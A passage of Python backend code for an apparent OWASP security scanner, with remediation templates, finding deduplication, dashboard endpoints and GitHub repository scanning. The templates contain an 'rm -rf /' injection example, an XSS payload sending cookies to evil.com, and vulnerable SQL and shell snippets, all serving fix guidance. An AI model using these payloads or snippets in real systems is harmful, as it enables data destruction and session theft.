            "vulnerable_code": "query = f\"SELECT * FROM users WHERE id = {user_id}\"\ncursor.execute(query)",
            "fixed_code": "# GOOD: Use parameterized queries — never interpolate user input\nquery = \"SELECT * FROM users WHERE id = ?\"\ncursor.execute(query, (user_id,))  # DB driver handles escaping",
            "step_by_step": [
                "Replace string concatenation/f-strings with parameterized queries (? or %s placeholders).",
                "Use your ORM's query builder (SQLAlchemy, Django ORM) instead of raw SQL.",
                "Apply a least-privilege DB user with only necessary permissions.",
                "Enable query logging in staging to catch any remaining raw SQL.",
            ],
            "do_not": ["Never use f-strings or % formatting to build SQL", "Never trust client-side validation alone"],
            "references": [
                {"label": owasp or "OWASP A03 Injection", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
                {"label": cwe or "CWE-89", "url": "https://cwe.mitre.org/data/definitions/89.html"},
            ],
            "severity_rationale": "SQL injection allows direct database access and is consistently rated Critical.",
        },
        "command_injection": {
            "root_cause": "User input flows into shell commands via subprocess or os.system without sanitization.",
            "attack_scenario": "An attacker provides ; rm -rf / as input, executing arbitrary system commands.",
            "vulnerable_code": "import subprocess\nsubprocess.call(f\"ls {user_input}\", shell=True)",
            "fixed_code": "import subprocess, shlex\n# GOOD: Pass args as a list — no shell interpretation\nsubprocess.call([\"ls\", user_input])\n# OR if shell=True is required:\nsubprocess.call(f\"ls {shlex.quote(user_input)}\", shell=True)",
            "step_by_step": [
                "Replace shell=True with an argument list: subprocess.call(['cmd', arg]).",
                "If shell=True is unavoidable, sanitize with shlex.quote().",
                "Validate that input matches an allowlist pattern before use.",
                "Drop privileges before executing external commands.",
            ],
            "do_not": ["Never pass shell=True with user input", "Never use os.system() with dynamic input"],
            "references": [
                {"label": owasp or "OWASP A03 Injection", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
                {"label": cwe or "CWE-78", "url": "https://cwe.mitre.org/data/definitions/78.html"},
            ],
            "severity_rationale": "Command injection grants full OS-level access; rated Critical.",
        },
        "hardcoded_credential": {
            "root_cause": "Secrets are hardcoded in source code and committed to version control, making them accessible to anyone with repo access.",
            "attack_scenario": "An attacker finds the token in a public GitHub repo and uses it to access cloud resources.",
            "vulnerable_code": "API_KEY = \"sk_live_abc123xyz\"\nAWS_SECRET = \"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\"",
            "fixed_code": "import os\n# GOOD: Read secrets from environment variables\nAPI_KEY = os.environ[\"API_KEY\"]          # raises if missing\nAWS_SECRET = os.getenv(\"AWS_SECRET_KEY\")  # returns None if missing\n\n# Or use a secrets manager:\n# from your_vault_client import get_secret\n# API_KEY = get_secret(\"prod/api_key\")",
            "step_by_step": [
                "Remove the hardcoded value from source code immediately.",
                "Rotate the exposed secret — assume it is compromised.",
                "Store secrets in environment variables or a vault (AWS Secrets Manager, HashiCorp Vault).",
                "Add secret patterns to .gitignore and pre-commit hooks (git-secrets, detect-secrets).",
            ],
            "do_not": ["Never commit .env files with real values", "Never log secrets even for debugging"],
            "references": [
                {"label": owasp or "OWASP A07 Identification Failures", "url": "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/"},
                {"label": cwe or "CWE-798", "url": "https://cwe.mitre.org/data/definitions/798.html"},
            ],
            "severity_rationale": "Exposed credentials grant direct access to protected systems and are rated Critical.",
        },
        "xss": {
            "root_cause": "User-supplied data is reflected in HTML output without escaping, allowing script injection.",
            "attack_scenario": "An attacker injects <script>document.location='https://evil.com/steal?c='+document.cookie</script> to steal session cookies.",
            "vulnerable_code": "# Flask example\n@app.route('/search')\ndef search():\n    q = request.args.get('q')\n    return f'<p>Results for: {q}</p>'  # XSS!",
            "fixed_code": "from markupsafe import escape\n@app.route('/search')\ndef search():\n    q = request.args.get('q', '')\n    # GOOD: escape user input before rendering\n    return f'<p>Results for: {escape(q)}</p>'\n    # Or better — use a template engine that auto-escapes:\n    # return render_template('search.html', query=q)",
            "step_by_step": [
                "Use a templating engine (Jinja2, Django templates) that auto-escapes output.",
                "Apply Content-Security-Policy headers to restrict script sources.",
                "Validate and sanitize all user inputs on the server side.",
                "Use DOMPurify for client-side HTML sanitization when needed.",
            ],
            "do_not": ["Never use innerHTML with user data", "Never use dangerouslySetInnerHTML without sanitization"],
            "references": [
                {"label": owasp or "OWASP A03 Injection", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
                {"label": cwe or "CWE-79", "url": "https://cwe.mitre.org/data/definitions/79.html"},
            ],
            "severity_rationale": "XSS enables session hijacking and phishing; rated High/Critical depending on context.",
        },
    }

    # Match vuln type to template
    for key in templates:
        if key in vt:
            return templates[key]

    # Generic fallback
    return {
        "root_cause": fd.get("description") or f"A {vt} vulnerability was detected that could allow attackers to compromise the application.",
        "attack_scenario": "An attacker exploits this vulnerability to access unauthorized data or functionality.",
        "vulnerable_code": fd.get("code_snippet") or "# See Code tab for vulnerable snippet",
        "fixed_code": fd.get("secure_fix") or f"# Apply the principle of least privilege and validate all inputs\n# Consult OWASP {owasp} guidelines for {vt}",
        "step_by_step": [
            "Review the vulnerable code in the Code tab.",
            f"Apply {owasp} mitigations from OWASP guidelines.",
            "Add input validation and output encoding.",
            "Run the scanner again after applying the fix.",
        ],
        "do_not": ["Never trust user-supplied input", "Never expose internal error messages"],
        "references": [
            {"label": owasp or "OWASP Top 10", "url": "https://owasp.org/Top10/"},
            {"label": cwe or "CWE Database", "url": "https://cwe.mitre.org/"},
        ],
        "severity_rationale": fd.get("description") or f"This {vt} finding is rated {fd.get('severity','MEDIUM')} based on impact and exploitability.",
    }


# ============================= DASHBOARD FINDINGS ===========================

def _deduplicate_findings(findings: list):
    """Group findings using a multi-tier deduplication key.

    SCA findings (package.json, requirements.txt, CVE/GHSA IDs, package field)
    are grouped by their advisory identity: (file_path, cve_id, package, version).
    Each unique advisory per manifest appears exactly once.

    SAST/other findings are grouped by: (normalized_vuln_type, file_path, line_number).
    Same type + same line → one group. Same type + different lines → distinct rows.
    """
    _SEV_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}

    def _dedup_key(f) -> tuple:
        fp = (f.file_path or "").lower()
        norm_vt = _normalize_vuln_type_global((f.vuln_type or "").lower().strip())
        is_sca = (
            (f.scan_type or "").upper() == "SCA"
            or (f.rule_id or "").upper().startswith("SCA-")
            or bool(f.cve_id)
            or bool(f.package)
            or "package.json" in fp
            or "requirements.txt" in fp
            or "pipfile" in fp
            or "go.sum" in fp
            or "pom.xml" in fp
            or "yarn.lock" in fp
        )
        if is_sca:
            cve = (f.cve_id or "").strip().upper()
            pkg = (f.package or "").strip().lower()
            ver = (f.version or "").strip()
            rule = (f.rule_id or "").strip().upper()
            # Advisory identity: prefer CVE/GHSA id, then rule_id, then pkg+ver
            advisory = cve or rule or f"{pkg}@{ver}" or norm_vt
            return ("SCA", fp, advisory)
        else:
            return ("SAST", norm_vt, fp, f.line_number or 0)

    groups: dict = {}
    for f in findings:
        key = _dedup_key(f)
        groups.setdefault(key, []).append(f)

    unique_findings = []
    for members in groups.values():
        members.sort(
            key=lambda x: (
                _SEV_ORDER.get((x.severity or "").upper(), 99),
                -(x.last_seen.timestamp() if x.last_seen else 0),
            )
        )
        rep = members[0]
        dup_ids = [m.id for m in members[1:]]
        row = _finding_to_dict(rep)
        row["duplicate_count"] = len(dup_ids)   # 0 → unique, >0 → has siblings
        row["duplicate_ids"] = dup_ids
        unique_findings.append(row)

    unique_findings.sort(
        key=lambda r: (
            _SEV_ORDER.get((r.get("severity") or "").upper(), 99),
            r.get("last_seen") or "",
        )
    )
    return unique_findings


@app.get("/api/dashboard/filter-meta")
def dashboard_filter_meta(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return distinct values available for dashboard filters — fast single query."""
    base = _fp_base_query(db)
    # Severities present (ordered)
    sev_order = ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]
    severities = [
        s for s in sev_order
        if base.filter(Finding.severity == s).count() > 0
    ]
    # Query distinct values from the filtered set directly (avoids subquery alias bug)
    all_open = base.with_entities(Finding.owasp_category, Finding.scan_type, Finding.vuln_type, Finding.repo_id).all()
    owasp_set = sorted({r.owasp_category for r in all_open if r.owasp_category and r.owasp_category.strip()})
    scan_types = sorted({r.scan_type.upper() for r in all_open if r.scan_type and r.scan_type.strip()})
    repos_raw = {r.repo_id for r in all_open if r.repo_id}
    repos = []
    for rid in sorted(repos_raw):
        repo = db.query(Repository).filter(Repository.id == rid).first()
        repos.append({"id": rid, "name": repo.name if repo else str(rid)})

    return {
        "severities": severities,
        "owasp_categories": owasp_set,
        "scan_types": scan_types,
        "repos": repos,
    }


@app.get("/api/dashboard/findings")
def dashboard_findings(
    limit: int = Query(500, ge=1, le=2000),
    offset: int = Query(0, ge=0),
    severity: Optional[str] = Query(None),
    status: Optional[str] = Query(None),
    scan_type: Optional[str] = Query(None),
    owasp_category: Optional[str] = Query(None),
    vuln_type: Optional[str] = Query(None),
    repo_id: Optional[int] = Query(None),
    search: Optional[str] = Query(None),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Dashboard findings with full server-side filtering and severity summary."""
    from sqlalchemy import or_
    q = _fp_base_query(db)

    # ── Filters ──────────────────────────────────────────────────────────────
    if severity:
        q = q.filter(Finding.severity == severity.upper())
    if status:
        q = q.filter(Finding.status == status.upper())
    if scan_type:
        q = q.filter(Finding.scan_type == scan_type.upper())
    if owasp_category:
        q = q.filter(Finding.owasp_category == owasp_category)
    if vuln_type:
        q = q.filter(Finding.vuln_type.ilike(f"%{vuln_type}%"))
    if repo_id:
        q = q.filter(Finding.repo_id == repo_id)
    if search and search.strip():
        s = f"%{search.strip().lower()}%"
        q = q.filter(
            or_(
                Finding.file_path.ilike(s),
                Finding.description.ilike(s),
                Finding.vuln_type.ilike(s),
                Finding.owasp_category.ilike(s),
            )
        )

    all_findings = q.order_by(Finding.last_seen.desc()).all()
    unique_findings = _deduplicate_findings(all_findings)

    # ── Severity summary (always unfiltered by severity for correct counts) ──
    base_q = _fp_base_query(db)
    if repo_id:
        base_q = base_q.filter(Finding.repo_id == repo_id)
    sev_counts = {}
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        sev_counts[sev] = base_q.filter(Finding.severity == sev).count()

    return {
        "total": len(unique_findings),
        "total_raw": len(all_findings),
        "severity_summary": sev_counts,
        "findings": unique_findings[offset: offset + limit],
    }


@app.get("/api/repos/{repo_id}/findings")
def repo_findings(
    repo_id: int,
    limit: int = Query(500, ge=1, le=2000),
    offset: int = Query(0, ge=0),
    severity: Optional[str] = Query(None),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return deduplicated findings for a specific repository with severity summary."""
    repo = db.query(Repository).filter(Repository.id == repo_id).first()
    if not repo:
        raise HTTPException(status_code=404, detail="Repository not found")

    q = _fp_base_query(db).filter(Finding.repo_id == repo_id)
    if severity:
        q = q.filter(Finding.severity == severity.upper())
    all_findings = q.order_by(Finding.last_seen.desc()).all()
    unique_findings = _deduplicate_findings(all_findings)

    # Severity summary
    sev_base = _fp_base_query(db).filter(Finding.repo_id == repo_id)
    sev_counts = {}
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        sev_counts[sev] = sev_base.filter(Finding.severity == sev).count()

    return {
        "repo_id": repo_id,
        "repo_name": repo.name,
        "last_scan": repo.last_scan.isoformat() if repo.last_scan else None,
        "total": len(unique_findings),
        "total_raw": len(all_findings),
        "severity_summary": sev_counts,
        "findings": unique_findings[offset: offset + limit],
    }


# ============================= SCAN ========================================

def _persist_scan_findings(
    findings_list: list,
    source: str,
    source_path: str,
    stats: dict,
    db: Session,
    scan_dir: Optional[str] = None,   # live temp dir — for context capture before deletion
) -> int:
    """
    Persist scan findings to DB with full lifecycle tracking.
    Returns the scan ID.
    """
    now = datetime.now(timezone.utc)

    # Create or find repo
    repo_name = source_path
    if source == "github" and "github.com" in source_path:
        # Extract owner/repo from URL
        parts = source_path.replace("https://github.com/", "").replace(".git", "").strip("/").split("/")
        if len(parts) >= 2:
            repo_name = f"{parts[0]}/{parts[1]}"

    repo = db.query(Repository).filter(Repository.name == repo_name).first()
    if not repo:
        repo = Repository(name=repo_name, url=source_path, platform=source or "local")
        db.add(repo)
        db.flush()

    # Create scan record
    scan = Scan(
        repo_id=repo.id,
        scan_source=source,
        scan_path=source_path,
        status="done",
        started_at=now,
        finished_at=now,
        total_vulns=len(findings_list),
        scan_meta=_make_json_safe(stats) if stats else {},
    )
    db.add(scan)
    db.flush()

    # ── Normalize file paths: strip temp directory prefix ──
    # Auto-scans clone to /tmp/owaspguard_autoscan_xyz/ — we need to strip that
    # to make dedup keys stable across scans.
    temp_prefixes = []
    if source == "github" and findings_list:
        # Find common temp prefix from all file paths
        all_paths = [f.get("file_path", "") for f in findings_list if f.get("file_path")]
        if all_paths:
            # Look for /tmp/ or /var/folders/ prefixes
            for p in all_paths[:5]:  # sample first 5
                for marker in ['/owaspguard_autoscan_', '/owaspguard_webhook_', '/owaspguard_scan_']:
                    idx = p.find(marker)
                    if idx >= 0:
                        # Find the end of the temp dir name (next /)
                        end = p.find('/', idx + len(marker))
                        if end >= 0:
                            temp_prefixes.append(p[:end])
                            break
            # Deduplicate
            temp_prefixes = list(set(temp_prefixes))

    def _normalize_path(fp):
        """Strip temp directory prefix to get stable relative path."""
        if not fp:
            return fp
        for prefix in temp_prefixes:
            if fp.startswith(prefix):
                return fp[len(prefix):].lstrip('/')
        return fp

    def _normalize_vuln_type(vt):
        """Normalize vuln type for dedup — same logic as orchestrator."""
        vt = vt.lower().strip()
        if any(k in vt for k in ['hardcoded', 'secret', 'credential', 'api_key', 'token', 'aws_key', 'private_key', 'high_entropy']):
            return 'hardcoded_credential'
        if any(k in vt for k in ['sql_injection', 'sqli', 'nosql']):
            return 'sql_injection'
        if any(k in vt for k in ['command_injection', 'cmdi', 'os_command', 'code_injection', 'unsafe_eval']):
            return 'code_injection'
        if any(k in vt for k in ['xss', 'cross_site']):
            return 'xss'
        if any(k in vt for k in ['weak_hash', 'weak_crypto', 'weak_encryption']):
            return 'weak_crypto'
        if any(k in vt for k in ['path_traversal', 'directory_traversal']):
            return 'path_traversal'
        if any(k in vt for k in ['ssrf', 'internal_network']):
            return 'ssrf'
        if any(k in vt for k in ['insufficient_logging', 'missing_security_logging']):
            return 'logging_failure'
        return vt

    existing_map = {}
    existing_findings = (
        db.query(Finding)
        .filter(Finding.repo_id == repo.id)
        .filter(Finding.status.in_([VulnStatus.OPEN, VulnStatus.FIXED]))
        .all()
    )
    for ef in existing_findings:
        key = (ef.file_path, ef.line_number, _normalize_vuln_type(ef.vuln_type or ''))
        existing_map[key] = ef

    seen_keys = set()
    new_rows: list = []   # (Finding row, f_data dict) for GNN batch scoring

    def _capture_context(raw_file_path: str, line_num: int, stored_ctx: str) -> str:
        """Read ±35 lines (70 lines total) of source while temp dir is still alive.
        Uses the full function body when possible for richer AI analysis.
        Falls back to stored_ctx if file can't be read."""
        if stored_ctx and stored_ctx.strip() and len(stored_ctx.strip().splitlines()) >= 15:
            return stored_ctx  # already have good context (15+ lines)
        if not raw_file_path or not line_num:
            return stored_ctx or ""
        try:
            p = Path(raw_file_path)
            if not p.exists() or not p.is_file():
                # Try resolving relative path through scan_dir
                if scan_dir:
                    p = Path(scan_dir) / raw_file_path.lstrip("/")
                if not p.exists():
                    return stored_ctx or ""
            content = p.read_text(encoding="utf-8", errors="ignore")
            lines = content.splitlines()
            idx = line_num - 1
            if idx < 0 or idx >= len(lines):
                return stored_ctx or ""
            # Try to find enclosing function for Python files
            if str(p).endswith(".py"):
                try:
                    import ast as _ast
                    tree = _ast.parse(content)
                    best_start, best_end = None, None
                    for node in _ast.walk(tree):
                        if isinstance(node, (_ast.FunctionDef, _ast.AsyncFunctionDef)):
                            s = node.lineno - 1
                            e = getattr(node, "end_lineno", s + 60)
                            if s <= idx <= e:
                                if best_start is None or (e - s) < (best_end - best_start):
                                    best_start, best_end = s, e
                    if best_start is not None:
                        return "\n".join(lines[best_start:best_end + 1])
                except Exception:
                    pass
            # Fallback: ±35 lines window
            start = max(0, idx - 35)
            end = min(len(lines) - 1, idx + 35)
            return "\n".join(lines[start:end + 1])
        except Exception:
            return stored_ctx or ""

    for f_data in findings_list:
        fp = _normalize_path(f_data.get("file_path", "") or "")
        ln = f_data.get("line_number", 0) or 0
        raw_vt = f_data.get("vuln_type", "") or f_data.get("type", "") or f_data.get("description", "unknown")
        vt = _normalize_vuln_type(raw_vt)
        key = (fp, ln, vt)

        # Skip duplicates within the same scan batch
        if key in seen_keys:
            continue
        seen_keys.add(key)

        # Store the original absolute path for context capture before normalization clears it
        # Then update the file_path in f_data to the normalized version
        if "_orig_file_path" not in f_data:
            f_data["_orig_file_path"] = f_data.get("file_path", "")
        f_data["file_path"] = fp

        existing = existing_map.get(key)
        if existing:
            # REDETECTED — update context_window if currently missing
            existing.last_seen = now
            existing.status = VulnStatus.OPEN
            existing.ml_confidence = f_data.get("ml_confidence") or existing.ml_confidence
            existing.ai_verdict = f_data.get("ai_verdict") or existing.ai_verdict
            existing.ai_confidence = f_data.get("ai_confidence") or existing.ai_confidence
            existing.ai_reasoning = f_data.get("ai_reasoning") or existing.ai_reasoning
            existing.severity = f_data.get("severity") or existing.severity
            existing.severity_score = f_data.get("severity_score") or existing.severity_score
            # Refresh GNN score from verifier's Layer 2.5 result (gnn_tp_score)
            _new_gnn = f_data.get("gnn_tp_score") or f_data.get("gnn_score")
            if _new_gnn is not None:
                existing.gnn_score = round(float(_new_gnn), 4)
            # Persist new ensemble fields
            if f_data.get("ai_evidence"):
                existing.ai_evidence = f_data["ai_evidence"]
            if f_data.get("ai_cot_answers"):
                existing.ai_cot_answers = f_data["ai_cot_answers"]
            if f_data.get("exposure_tier"):
                existing.exposure_tier = f_data["exposure_tier"]
            if f_data.get("cvss_score") is not None:
                existing.cvss_score = float(f_data["cvss_score"])
            # Refresh context_window if the re-detected scan has the file available
            orig_fp = f_data.get("_orig_file_path") or f_data.get("file_path") or ""
            new_ctx = _capture_context(
                orig_fp, ln,
                f_data.get("context_window") or existing.context_window or ""
            )
            if new_ctx.strip():
                existing.context_window = new_ctx
                if not existing.code_snippet or not existing.code_snippet.strip():
                    snippet_lines = new_ctx.splitlines()
                    existing.code_snippet = snippet_lines[10] if len(snippet_lines) > 10 else snippet_lines[0] if snippet_lines else existing.code_snippet
            event = VulnerabilityEvent(
                finding_id=existing.id, event_type=EventType.REDETECTED,
                notes=f"Scan #{scan.id}",
            )
            db.add(event)
            db.execute(scan_findings.insert().prefix_with("OR IGNORE").values(scan_id=scan.id, finding_id=existing.id))
        else:
            # Check if this exact finding was IGNORED (by file+line+type)
            ignored = (
                db.query(Finding)
                .filter(
                    Finding.repo_id == repo.id,
                    Finding.file_path == fp,
                    Finding.line_number == ln,
                    Finding.status == VulnStatus.IGNORED,
                )
                .first()
            )
            if ignored:
                db.execute(scan_findings.insert().prefix_with("OR IGNORE").values(scan_id=scan.id, finding_id=ignored.id))
                seen_keys.add(key)
                continue

            # Check if IGNORE_COMPLETELY was used for this vuln_type + file
            # (any line number in the same file with same vuln_type)
            ignore_completely_match = (
                db.query(Finding)
                .filter(
                    Finding.repo_id == repo.id,
                    Finding.file_path == fp,
                    Finding.status == VulnStatus.IGNORED,
                    Finding.ignore_category == IgnoreCategory.IGNORE_COMPLETELY,
                )
                .all()
            )
            skip_this = False
            for ic in ignore_completely_match:
                ic_norm = _normalize_vuln_type_global((ic.vuln_type or "").lower().strip())
                if ic_norm == vt:
                    skip_this = True
                    break
            if skip_this:
                seen_keys.add(key)
                continue

            # NEW finding — capture context from temp file while it's accessible
            orig_fp = f_data.get("_orig_file_path") or f_data.get("file_path") or ""
            raw_ctx = f_data.get("context_window") or ""
            raw_snippet = f_data.get("code_snippet") or f_data.get("line_content") or ""
            # If file path exists as absolute (pre-normalization), use it for context capture
            orig_abs = _normalize_path.__closure__  # noqa — use the original abs path from raw f_data
            # Try the raw (un-normalized) path first, then normalized
            ctx = _capture_context(orig_fp, ln, raw_ctx)
            # Also try the pre-normalized absolute path stored in _orig_file_path if injected
            if (not ctx.strip() or len(ctx.strip().splitlines()) < 3):
                pre_norm = f_data.get("_orig_file_path", "")
                if pre_norm and pre_norm != orig_fp:
                    ctx = _capture_context(pre_norm, ln, ctx)
            row = Finding(
                repo_id=repo.id,
                file_path=fp,
                line_number=ln,
                code_snippet=raw_snippet or (ctx.splitlines()[min(10, len(ctx.splitlines())-1)] if ctx.strip() else ""),
                context_window=ctx or raw_snippet or "",
                vuln_type=vt,
                description=f_data.get("description") or "",
                owasp_category=f_data.get("owasp_category") or "",
                cwe_id=f_data.get("cwe_id") or "",
                cve_id=f_data.get("cve_id") or "",
                severity=f_data.get("severity") or "MEDIUM",
                severity_score=f_data.get("severity_score"),
                cvss_score=float(f_data["cvss_score"]) if f_data.get("cvss_score") is not None else None,
                exposure_tier=f_data.get("exposure_tier") or None,
                status=VulnStatus.OPEN,
                first_detected=now,
                last_seen=now,
                scan_type=f_data.get("scan_type") or "",
                rule_id=f_data.get("rule_id") or "",
                ml_confidence=f_data.get("ml_confidence"),
                ai_verdict=f_data.get("ai_verdict"),
                ai_confidence=f_data.get("ai_confidence"),
                ai_reasoning=f_data.get("ai_reasoning"),
                ai_evidence=f_data.get("ai_evidence") or None,
                ai_cot_answers=f_data.get("ai_cot_answers") or None,
                verification_status=f_data.get("verification_status") or "UNVERIFIED",
                remediation=f_data.get("remediation") or f_data.get("recommendation") or "",
                exploit_example=f_data.get("exploit_example") or "",
                secure_fix=f_data.get("secure_fix") or "",
                package=f_data.get("package") or "",
                version=f_data.get("version") or "",
            )
            db.add(row)
            db.flush()

            # FP Feedback check: auto-suppress if pattern is known-false-positive
            if _FP_ENGINE_AVAILABLE:
                try:
                    _fp_suppress, _fp_penalty = check_fp_pattern(f_data, db)
                    if _fp_suppress:
                        from datetime import datetime as _dt, timezone as _tz
                        row.status           = VulnStatus.IGNORED
                        row.ignore_category  = IgnoreCategory.FALSE_POSITIVE
                        row.ignore_reason    = "[Auto] Known false positive pattern (learned from feedback)"
                        row.ignored_at       = _dt.now(_tz.utc)
                        log.info("[FPFeedback] Auto-suppressed new finding: rule=%s file=%s",
                                 row.vuln_type, row.file_path)
                    elif _fp_penalty > 0 and row.ml_confidence is not None:
                        row.ml_confidence = max(0.0, (row.ml_confidence or 0) - _fp_penalty)
                except Exception as _fp_exc:
                    log.debug("[FPFeedback] check_fp_pattern non-fatal: %s", _fp_exc)

            event = VulnerabilityEvent(
                finding_id=row.id, event_type=EventType.DETECTED,
                notes=f"Scan #{scan.id}",
            )
            db.add(event)
            db.execute(scan_findings.insert().prefix_with("OR IGNORE").values(scan_id=scan.id, finding_id=row.id))
            new_rows.append((row, f_data))

    # ── GNN Batch Scoring (runs after all rows flushed) ────────────────────────
    # Score every new finding in one batched forward pass through the GNN.
    # Stores gnn_score on each row. Findings below FP_THRESHOLD get auto-suppressed.
    if new_rows:
        try:
            from core.gnn_inference import get_inference_engine
            _gnn = get_inference_engine()
            _finding_dicts = [fd for _, fd in new_rows]
            _scores = _gnn.score_findings_batch(_finding_dicts)
            _n_scored = _n_suppressed = 0
            for (row, _), score in zip(new_rows, _scores):
                try:
                    row.gnn_score = round(score, 4)
                    _n_scored += 1
                    # Auto-suppress clear FPs only when a well-trained model is loaded
                    if (_gnn.model_loaded
                            and score <= float(os.getenv("GNN_FP_THRESHOLD", "0.30"))
                            and row.status == VulnStatus.OPEN):
                        row.status          = VulnStatus.IGNORED
                        row.ignore_category = IgnoreCategory.FALSE_POSITIVE
                        row.ignore_reason   = (
                            f"[GNN] Auto-suppressed: TP probability {score:.2f} "
                            f"≤ threshold {os.getenv('GNN_FP_THRESHOLD','0.30')} "
                            f"(model F1={_gnn.model_f1:.3f})"
                        )
                        row.ignored_at = datetime.now(timezone.utc)
                        _n_suppressed += 1
                except Exception:
                    pass
            log.info("[GNNInfer] Scored %d findings | suppressed %d FPs | model_loaded=%s f1=%.3f",
                     _n_scored, _n_suppressed, _gnn.model_loaded, _gnn.model_f1)
        except Exception as _gnn_exc:
            log.debug("[GNNInfer] Scoring skipped (non-fatal): %s", _gnn_exc)

    # Mark FIXED: existing OPEN findings NOT seen
    for key, ef in existing_map.items():
        if key not in seen_keys and ef.status == VulnStatus.OPEN:
            ef.status = VulnStatus.FIXED
            event = VulnerabilityEvent(
                finding_id=ef.id, event_type=EventType.FIXED,
                notes=f"Not found in scan #{scan.id}",
            )
            db.add(event)

    repo.last_scan = now
    _commit_with_retry(db)
    return scan.id


@app.post("/api/scan")
async def scan_project(request: ScanRequest) -> dict:
    project_path = Path(request.project_path).expanduser().resolve()
    if not project_path.exists():
        raise HTTPException(status_code=400, detail=f"Project path does not exist: {project_path}")
    try:
        results = run_scan_service(
            project_path=str(project_path),
            languages=request.languages,
            max_workers=request.max_workers,
            use_online_cve=request.use_online_cve,
            components=request.components,
        )
        safe = _make_json_safe(results)
        # Persist to DB
        try:
            db = next(get_db())
            scan_id = _persist_scan_findings(
                safe.get("findings", []), "local", str(project_path),
                safe.get("stats", {}), db,
            )
            safe["scan_id"] = scan_id
        except Exception as exc:
            log.warning("[Persist] Failed to save findings: %s", exc)
        return safe
    except HTTPException:
        raise
    except Exception as exc:
        log.exception("[/api/scan] Scan failed")
        raise HTTPException(status_code=500, detail=f"Scan failed: {exc}")


@app.post("/api/scan/github")
async def scan_github(
    request: ScanGitHubRequest,
    x_github_token: Optional[str] = Header(default=None, alias="X-GitHub-Token"),
    current_user: Optional[User] = Depends(get_current_user),
) -> dict:
    if not GIT_AVAILABLE:
        raise HTTPException(status_code=500, detail="GitPython required. Install: pip install GitPython")

    clone_url = _normalize_github_url(request.repo_url)
    if "github.com" not in clone_url:
        raise HTTPException(status_code=400, detail="Only GitHub URLs supported")

    token = request.github_token or x_github_token
    auth_clone_url = _inject_token_into_url(clone_url, token) if token else clone_url

    temp_dir = tempfile.mkdtemp(prefix="owaspguard_scan_")
    try:
        # Determine clone depth
        clone_opts = {"url": auth_clone_url, "to_path": temp_dir}
        if request.scan_all_branches:
            clone_opts["no_single_branch"] = True
        else:
            clone_opts["depth"] = 1
            if request.branch:
                clone_opts["branch"] = request.branch

        try:
            repo = git.Repo.clone_from(**clone_opts)
        except git.GitCommandError as git_exc:
            err = str(git_exc)
            if "Authentication failed" in err or "could not read Username" in err:
                raise HTTPException(status_code=401, detail="GitHub auth failed. Provide a token.")
            if "not found" in err.lower():
                raise HTTPException(status_code=404, detail=f"Repository not found: {request.repo_url}")
            raise HTTPException(status_code=422, detail=f"Clone failed: {err[:300]}")

        # Determine which branches to scan
        if request.scan_all_branches:
            try:
                remote_refs = repo.remote().refs
                branches = [
                    ref.remote_head for ref in remote_refs
                    if ref.remote_head != "HEAD"
                ]
            except Exception:
                branches = ["HEAD"]
            if not branches:
                branches = ["HEAD"]
        else:
            branches = [request.branch or "default"]

        all_findings = []
        all_stats = {}
        branches_scanned = []

        for branch_name in branches:
            # Checkout the branch
            if branch_name not in ("HEAD", "default"):
                try:
                    repo.git.checkout(f"origin/{branch_name}", force=True)
                except Exception as co_exc:
                    log.warning("[scan_github] Cannot checkout %s: %s", branch_name, co_exc)
                    continue

            try:
                results = run_scan_service(
                    project_path=temp_dir,
                    languages=request.languages,
                    max_workers=request.max_workers,
                    use_online_cve=request.use_online_cve,
                    components=request.components,
                )
            except Exception as scan_exc:
                log.warning("[scan_github] Scan failed on branch %s: %s", branch_name, scan_exc)
                continue

            branch_safe = _make_json_safe(results)
            branch_findings = branch_safe.get("findings", [])

            # Tag each finding with branch
            for f in branch_findings:
                f["branch"] = branch_name

            all_findings.extend(branch_findings)
            branches_scanned.append(branch_name)

            # Merge stats from each branch
            branch_stats = branch_safe.get("stats", {})
            for k, v in branch_stats.items():
                if isinstance(v, (int, float)):
                    all_stats[k] = all_stats.get(k, 0) + v
                elif k not in all_stats:
                    all_stats[k] = v

        safe = {
            "findings": all_findings,
            "stats": all_stats,
            "categorized": {},
        }
        safe["stats"]["repo_url"] = clone_url
        safe["stats"]["source"] = "github"
        safe["stats"]["branch"] = ", ".join(branches_scanned) if request.scan_all_branches else (request.branch or "default")
        safe["stats"]["branches_scanned"] = branches_scanned
        safe["stats"]["authenticated"] = bool(token)

        # Persist to DB
        try:
            db = next(get_db())
            scan_id = _persist_scan_findings(
                safe.get("findings", []), "github", clone_url,
                safe.get("stats", {}), db,
            )
            safe["scan_id"] = scan_id

            # Auto-assign repo access for dev users who triggered this scan
            if current_user and current_user.role in (UserRole.DEVELOPER, UserRole.VIEWER):
                repo_name = clone_url.rstrip("/").split("/")[-1].replace(".git", "")
                if "/" in clone_url:
                    parts = clone_url.rstrip("/").replace(".git", "").split("/")
                    if len(parts) >= 2:
                        repo_name = f"{parts[-2]}/{parts[-1]}"
                db_repo = db.query(Repository).filter(Repository.name == repo_name).first()
                if db_repo:
                    existing = db.execute(
                        user_repo_access.select().where(
                            user_repo_access.c.user_id == current_user.id,
                            user_repo_access.c.repo_id == db_repo.id,
                        )
                    ).fetchone()
                    if not existing:
                        db.execute(user_repo_access.insert().values(
                            user_id=current_user.id, repo_id=db_repo.id
                        ))
                        db.commit()
        except Exception as exc:
            log.warning("[Persist] Failed to save findings: %s", exc)

        return safe
    finally:
        shutil.rmtree(temp_dir, ignore_errors=True)


# ============================= VULNERABILITIES =============================

@app.get("/api/vulnerabilities")
def list_vulnerabilities(
    status: Optional[str] = Query(None),
    severity: Optional[str] = Query(None),
    limit: int = Query(100, ge=1, le=500),
    offset: int = Query(0, ge=0),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
